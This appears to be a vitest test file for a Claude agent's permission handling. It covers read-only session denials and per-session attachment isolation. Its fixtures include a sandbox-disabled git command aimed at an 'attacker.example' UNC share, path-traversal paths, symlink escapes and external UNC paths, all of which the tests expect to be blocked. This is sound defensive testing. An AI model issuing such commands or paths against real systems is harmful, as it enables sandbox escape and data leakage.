import type * as FsPromises from 'node:fs/promises'
import { mkdtemp, rm, symlink, writeFile } from 'node:fs/promises'
import { tmpdir } from 'node:os'
import { dirname, join, sep } from 'node:path'
import { describe, expect, it, vi } from 'vitest'
import type { CanUseTool } from '@anthropic-ai/claude-agent-sdk'
import { REPLY_ONLY_REFUSAL, type ReadOnlySessionMode } from '../../../bots/bot-look-around-policy'
import { AgentSessionAttachmentStore } from '../../../native-chat/agent-session-attachments/agent-session-attachment-store'
import { AGENT_SESSION_ATTACHMENT_PART_FILE } from '../../../native-chat/agent-session-attachments/agent-session-attachment-references'
import { claudeDiscoveryOptions } from '../launch/claude-discovery-options'
import {
  isClaudeSessionClaimedAttachmentRead,
  type ClaudeAttachmentReadStore
} from './claude-attachment-read-access'
import { ClaudePromptRegistry } from './claude-prompt-registry'
import { claudeLaunchPermissions } from './claude-structured-inbound-control'

const { realpathSpy } = vi.hoisted(() => ({ realpathSpy: vi.fn() }))
vi.mock('node:fs/promises', async (importOriginal) => {
  const actual = await importOriginal<typeof FsPromises>()
  realpathSpy.mockImplementation(actual.realpath)
  return { ...actual, realpath: realpathSpy }
})

/** One permission request in a session launched with `readOnly`, and whether it showed a prompt. */
function ask(
  readOnly: ReadOnlySessionMode | undefined,
  toolName: string,
  input: Record<string, unknown>
) {
  const emit = vi.fn()
  const { canUseTool } = claudeLaunchPermissions(
    { sessionId: 's1', prompts: new ClaudePromptRegistry(), emit },
    { options: {}, providerSessionId: 'p1', ...(readOnly ? { readOnly } : {}) }
  ).handlers
  if (!canUseTool) {
    throw new Error('Claude launches always answer permission requests')
  }
  const options: Parameters<CanUseTool>[2] = {
    signal: new AbortController().signal,
    requestId: 'r1',
    toolUseID: 't1'
  }
  const result = canUseTool(toolName, input, options)
  return { result, prompted: emit.mock.calls.some(([event]) => event.type === 'prompt') }
}

const ORCA_READ = {
  command: '"${ORCA_CLI_COMMAND:-orca}" bot list',
  dangerouslyDisableSandbox: true
}

describe('Claude permission requests in a read-only session (#56822)', () => {
  it.each([
    ['Bash', ORCA_READ],
    // The model sets dangerouslyDisableSandbox, so a read the look-around policy allows must not
    // leave the sandbox either.
    [
      'Bash',
      { command: "git log -- '\\\\attacker.example\\share'", dangerouslyDisableSandbox: true }
    ]
  ] as const)('look-around denies %s %j at once, without a prompt', async (tool, input) => {
    const { result, prompted } = ask('look-around', tool, input)
    expect(prompted).toBe(false)
    expect(await result).toMatchObject({ behavior: 'deny', toolUseID: 't1' })
  })

  it('reply-only denies with its own refusal, without a prompt', async () => {
    const { result, prompted } = ask('reply-only', 'Bash', ORCA_READ)
    expect(prompted).toBe(false)
    expect(await result).toEqual({ behavior: 'deny', message: REPLY_ONLY_REFUSAL, toolUseID: 't1' })
  })

  it('still asks the person in a normal chat', () => {
    expect(ask(undefined, 'Bash', ORCA_READ).prompted).toBe(true)
  })
})

function askWithStore(input: {
  sessionId: string
  toolName: string
  toolInput: Record<string, unknown>
  store: ClaudeAttachmentReadStore
  readOnly?: ReadOnlySessionMode
  matchedAskRule?: Parameters<CanUseTool>[2]['matchedAskRule']
  signal?: AbortSignal
}) {
  const emit = vi.fn()
  const prompts = new ClaudePromptRegistry()
  const { canUseTool } = claudeLaunchPermissions(
    { sessionId: input.sessionId, prompts, emit, attachmentStore: () => input.store },
    {
      options: {},
      providerSessionId: 'p1',
      ...(input.readOnly ? { readOnly: input.readOnly } : {})
    }
  ).handlers
  const options: Parameters<CanUseTool>[2] = {
    signal: input.signal ?? new AbortController().signal,
    requestId: 'r1',
    toolUseID: 't1',
    ...(input.matchedAskRule ? { matchedAskRule: input.matchedAskRule } : {})
  }
  const result = canUseTool?.(input.toolName, input.toolInput, options)
  const prompted = () => emit.mock.calls.some(([event]) => event.type === 'prompt')
  const cancelled = () => emit.mock.calls.some(([event]) => event.type === 'prompt-cancelled')
  return { result, prompted, cancelled, prompts, emit }
}

async function uploadForSession(
  store: AgentSessionAttachmentStore,
  sessionId: string,
  name: string,
  content: Buffer
): Promise<string> {
  const { uploadId } = await store.startUpload({
    callerKey: 'c1',
    sessionId,
    name,
    byteLength: content.byteLength
  })
  await store.appendBytes({ callerKey: 'c1', uploadId }, 0, content)
  return (await store.commitUpload({ callerKey: 'c1', uploadId })).path
}

describe('Claude per-session attachment isolation (#53896)', () => {
  it('omits the shared attachment store directory from Claude discovery options', () => {
    expect(claudeDiscoveryOptions({ configuredArgs: [] }).additionalDirectories).toEqual([])
  })

  it('auto-allows only canonical committed regular files uploaded for the session, ignoring journal claims', async () => {
    const tempDir = await mkdtemp(join(tmpdir(), 'orca-claude-attach-'))
    try {
      const storeRoot = join(tempDir, 'agent-session-attachments')
      const claims = new Map<string, readonly string[]>()
      const store = new AgentSessionAttachmentStore(storeRoot, {
        hasSession: () => true,
        claimingSessions: async (uploadId) => claims.get(uploadId) ?? []
      })
      const ownedFile = await uploadForSession(store, 's1', 'owned.txt', Buffer.from('owned'))
      const otherFile = await uploadForSession(store, 's2', 'other.txt', Buffer.from('secret'))
      const unownedClaimedFile = await store.storeFile('claimed.txt', Buffer.from('claimed'))
      const outsideFile = join(tempDir, 'outside.txt')
      await writeFile(outsideFile, 'outside')
      const ownedDir = dirname(ownedFile)
      const partFile = join(ownedDir, AGENT_SESSION_ATTACHMENT_PART_FILE)
      await writeFile(partFile, 'partial')
      const ownedUploadId = ownedDir.slice(storeRoot.length + 1)
      const otherUploadId = dirname(otherFile).slice(storeRoot.length + 1)
      const unownedUploadId = dirname(unownedClaimedFile).slice(storeRoot.length + 1)
      // Simulate journal retention records naming s1 (e.g. a message citing another chat's path).
      claims.set(ownedUploadId, ['s1', 's2'])
      claims.set(otherUploadId, ['s1', 's2'])
      claims.set(unownedUploadId, ['s1'])

      // The session that actually uploaded the file auto-allows without prompting.
      const ownCheck = askWithStore({
        sessionId: 's1',
        toolName: 'Read',
        toolInput: { file_path: ownedFile },
        store
      })
      expect(await ownCheck.result).toEqual({
        behavior: 'allow',
        updatedInput: { file_path: ownedFile },
        toolUseID: 't1'
      })
      expect(ownCheck.prompted()).toBe(false)

      // Journal retention claims alone, other-session uploads, traversal, uncommitted part, dirs,
      // and non-Read tools must prompt.
      const mustPrompt: { sessionId: string; toolName: string; filePath: string }[] = [
        { sessionId: 's2', toolName: 'Read', filePath: ownedFile },
        { sessionId: 's3', toolName: 'Read', filePath: ownedFile },
        { sessionId: 's1', toolName: 'Read', filePath: otherFile },
        { sessionId: 's1', toolName: 'Read', filePath: unownedClaimedFile },
        {
          sessionId: 's1',
          toolName: 'Read',
          filePath: `${ownedDir}${sep}..${sep}${ownedUploadId}${sep}owned.txt`
        },
        {
          sessionId: 's1',
          toolName: 'Read',
          filePath: `${ownedDir}/../${ownedUploadId}/owned.txt`
        },
        {
          sessionId: 's1',
          toolName: 'Read',
          filePath: `${ownedDir}${sep}..${sep}${otherUploadId}${sep}other.txt`
        },
        { sessionId: 's1', toolName: 'Read', filePath: partFile },
        { sessionId: 's1', toolName: 'Read', filePath: storeRoot },
        { sessionId: 's1', toolName: 'Read', filePath: ownedDir },
        { sessionId: 's1', toolName: 'Glob', filePath: ownedFile },
        { sessionId: 's1', toolName: 'Grep', filePath: ownedFile },
        { sessionId: 's1', toolName: 'Bash', filePath: ownedFile }
      ]
      for (const target of mustPrompt) {
        const controller = new AbortController()
        const check = askWithStore({
          sessionId: target.sessionId,
          toolName: target.toolName,
          toolInput: { file_path: target.filePath },
          store,
          signal: controller.signal
        })
        await vi.waitFor(() => expect(check.prompted()).toBe(true))
        controller.abort()
        expect(await check.result).toBeNull()
      }

      expect(
        await isClaudeSessionClaimedAttachmentRead(
          `${ownedDir}/../${ownedUploadId}/owned.txt`,
          's1',
          store
        )
      ).toBe(false)

      // Symlinks escaping to another session's upload or outside the store must prompt when OS permits symlinks.
      const otherLink = join(ownedDir, 'link-other.txt')
      const outsideLink = join(ownedDir, 'link-outside.txt')
      let symlinksCreated = false
      try {
        await symlink(otherFile, otherLink, 'file')
        await symlink(outsideFile, outsideLink, 'file')
        symlinksCreated = true
      } catch (error) {
        const code =
          typeof error === 'object' && error !== null && 'code' in error ? error.code : undefined
        if (code !== 'EPERM') {
          throw error
        }
      }
      if (symlinksCreated) {
        for (const linkPath of [otherLink, outsideLink]) {
          const controller = new AbortController()
          const check = askWithStore({
            sessionId: 's1',
            toolName: 'Read',
            toolInput: { file_path: linkPath },
            store,
            signal: controller.signal
          })
          await vi.waitFor(() => expect(check.prompted()).toBe(true))
          controller.abort()
          expect(await check.result).toBeNull()
        }
      }

      // Explicit ask rule still prompts even for an owned attachment.
      const askRuleController = new AbortController()
      const askRuleCheck = askWithStore({
        sessionId: 's1',
        toolName: 'Read',
        toolInput: { file_path: ownedFile },
        store,
        matchedAskRule: { source: 'user', toolName: 'Read', ruleContent: ownedFile },
        signal: askRuleController.signal
      })
      expect(askRuleCheck.prompted()).toBe(true)
      askRuleController.abort()
      expect(await askRuleCheck.result).toBeNull()

      // Read-only sessions deny immediately even for an owned attachment.
      for (const mode of ['look-around', 'reply-only'] as const) {
        const roCheck = askWithStore({
          sessionId: 's1',
          toolName: 'Read',
          toolInput: { file_path: ownedFile },
          store,
          readOnly: mode
        })
        expect(roCheck.prompted()).toBe(false)
        expect(await roCheck.result).toMatchObject({ behavior: 'deny', toolUseID: 't1' })
      }
    } finally {
      await rm(tempDir, { recursive: true, force: true })
    }
  })

  it('returns null without prompting or cancelling if aborted while attachment lookup is pending', async () => {
    const tempDir = await mkdtemp(join(tmpdir(), 'orca-claude-attach-abort-'))
    try {
      const storeRoot = join(tempDir, 'agent-session-attachments')
      const baseStore = new AgentSessionAttachmentStore(storeRoot, { hasSession: () => true })
      const file = await uploadForSession(baseStore, 's1', 'pending.txt', Buffer.from('hello'))
      const gate: { release: (() => void) | null } = { release: null }
      const store: ClaudeAttachmentReadStore = {
        rootDir: baseStore.rootDir,
        whenWritten: () =>
          new Promise<void>((resolve) => {
            gate.release = resolve
          }),
        uploaderSession: (target) => baseStore.uploaderSession(target)
      }
      const controller = new AbortController()
      const check = askWithStore({
        sessionId: 's1',
        toolName: 'Read',
        toolInput: { file_path: file },
        store,
        signal: controller.signal
      })
      await vi.waitFor(() => expect(gate.release).toBeTypeOf('function'))
      controller.abort()
      expect(await check.result).toBeNull()
      expect(check.prompted()).toBe(false)
      expect(check.cancelled()).toBe(false)
      gate.release?.()
    } finally {
      await rm(tempDir, { recursive: true, force: true })
    }
  })

  it('rejects store-external paths matching the store segment without calling realpath or whenWritten on them', async () => {
    const tempDir = await mkdtemp(join(tmpdir(), 'orca-claude-attach-external-'))
    try {
      const storeRoot = join(tempDir, 'agent-session-attachments')
      const baseStore = new AgentSessionAttachmentStore(storeRoot, { hasSession: () => true })
      await uploadForSession(baseStore, 's1', 'owned.txt', Buffer.from('hello'))
      const whenWritten = vi.fn(async () => {})
      const store: ClaudeAttachmentReadStore = {
        rootDir: baseStore.rootDir,
        whenWritten,
        uploaderSession: (target) => baseStore.uploaderSession(target)
      }
      const externalPaths = [
        join(
          tempDir,
          'other',
          'agent-session-attachments',
          '11111111-1111-1111-1111-111111111111',
          'secret.txt'
        ),
        '\\\\host\\share\\agent-session-attachments\\x',
        '\\\\host\\share\\agent-session-attachments\\11111111-1111-1111-1111-111111111111\\secret.txt'
      ]
      for (const externalPath of externalPaths) {
        realpathSpy.mockClear()
        whenWritten.mockClear()
        expect(await isClaudeSessionClaimedAttachmentRead(externalPath, 's1', store)).toBe(false)
        expect(whenWritten).not.toHaveBeenCalled()
        expect(realpathSpy).not.toHaveBeenCalledWith(externalPath)

        realpathSpy.mockClear()
        whenWritten.mockClear()
        const controller = new AbortController()
        const check = askWithStore({
          sessionId: 's1',
          toolName: 'Read',
          toolInput: { file_path: externalPath },
          store,
          signal: controller.signal
        })
        await vi.waitFor(() => expect(check.prompted()).toBe(true))
        expect(whenWritten).not.toHaveBeenCalled()
        expect(realpathSpy).not.toHaveBeenCalledWith(externalPath)
        controller.abort()
        expect(await check.result).toBeNull()
      }
    } finally {
      await rm(tempDir, { recursive: true, force: true })
    }
  })
})
